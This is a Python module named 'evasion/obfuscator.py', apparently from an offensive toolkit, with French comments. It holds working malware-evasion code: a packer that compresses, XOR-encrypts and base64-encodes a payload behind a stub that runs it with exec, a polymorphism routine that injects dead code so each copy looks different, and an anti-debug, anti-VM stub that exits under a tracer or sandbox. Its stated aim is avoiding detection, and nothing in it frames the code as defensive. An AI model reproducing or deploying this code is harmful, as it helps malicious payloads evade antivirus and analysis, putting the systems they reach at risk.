#!/usr/bin/env python3
# modules/evasion/obfuscator.py - Obfuscation et polymorphisme

import base64
import zlib
import random
import string

class Obfuscator:
    """Obfuscation de code pour éviter la détection"""
    
    def __init__(self):
        self.key = ''.join(random.choices(string.ascii_letters, k=16))
        
    def xor_encrypt(self, data, key):
        """Chiffrement XOR simple"""
        return bytes([data[i] ^ key[i % len(key)] for i in range(len(data))])
        
    def obfuscate_payload(self, payload):
        """Obfusquer un payload"""
        # 1. Compression
        compressed = zlib.compress(payload.encode())
        
        # 2. Chiffrement XOR
        key = random.randbytes(16)
        encrypted = self.xor_encrypt(compressed, key)
        
        # 3. Encodage base64
        encoded = base64.b64encode(encrypted).decode()
        
        # 4. Générer le stub de déchargement
        stub = f"""
import base64, zlib
_key = {list(key)}
_data = base64.b64decode('{encoded}')
_decrypted = bytes([_data[i] ^ _key[i % len(_key)] for i in range(len(_data))])
exec(zlib.decompress(_decrypted))
"""
        return stub
        
    def polymorphic_code(self, code):
        """Générer du code polymorphique qui change à chaque exécution"""
        # Ajouter du code mort
        dead_code_templates = [
            "for _ in range({}): pass",
            "[x**2 for x in range({})]",
            "import hashlib; hashlib.md5(b'{}')",
            "len([i for i in range({})])",
            "sum(range({}))"
        ]
        
        dead_code = []
        for _ in range(random.randint(3, 7)):
            template = random.choice(dead_code_templates)
            param = random.randint(10, 100)
            dead_code.append(template.format(param))
            
        # Changer les noms de variables
        var_names = [''.join(random.choices(string.ascii_lowercase, k=3)) for _ in range(5)]
        
        # Injecter le code mort
        lines = code.split('\n')
        for i, dc in enumerate(dead_code):
            pos = random.randint(0, len(lines))
            lines.insert(pos, f"    {dc}  # Dead code")
            
        # Ajouter un commentaire variable
        comment = "# " + ''.join(random.choices(string.ascii_letters + string.digits, k=random.randint(10, 30)))
        lines.insert(0, comment)
        
        return '\n'.join(lines)
        
    def anti_debug_stub(self):
        """Ajouter des anti-débogage au code"""
        return """
import sys
import time

# Anti-debug
if sys.gettrace() is not None:
    sys.exit(0)

# Anti-VM timing
start = time.time()
for _ in range(1000000):
    pass
if time.time() - start < 0.05:
    sys.exit(0)
"""
